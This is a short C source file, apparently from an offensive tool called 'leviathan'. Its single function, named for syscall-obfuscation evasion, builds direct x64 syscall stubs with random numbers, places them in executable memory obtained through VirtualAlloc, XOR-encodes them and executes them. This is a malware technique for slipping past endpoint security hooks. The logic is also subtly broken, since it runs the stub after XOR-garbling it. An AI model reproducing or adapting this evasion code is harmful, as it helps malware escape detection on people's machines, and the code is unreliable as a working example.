#include "../include/leviathan.h"
void lv_evade_syscall_obfuscate(void){for(int i=0;i<100;i++){u8 stub[]={0x4C,0x8B,0xD1,0xB8,0,0,0,0,0x0F,0x05,0xC3};u32 idx=rand()%400;*(u32*)(stub+4)=idx;void*exec=VirtualAlloc(0,4096,0x3000,0x40);memcpy(exec,stub,sizeof(stub));u8 key=(u8)(__rdtsc()&0xFF);for(int j=0;j<sizeof(stub);j++)((u8*)exec)[j]^=key;((void(*)())exec)();VirtualFree(exec,0,0x8000);}}
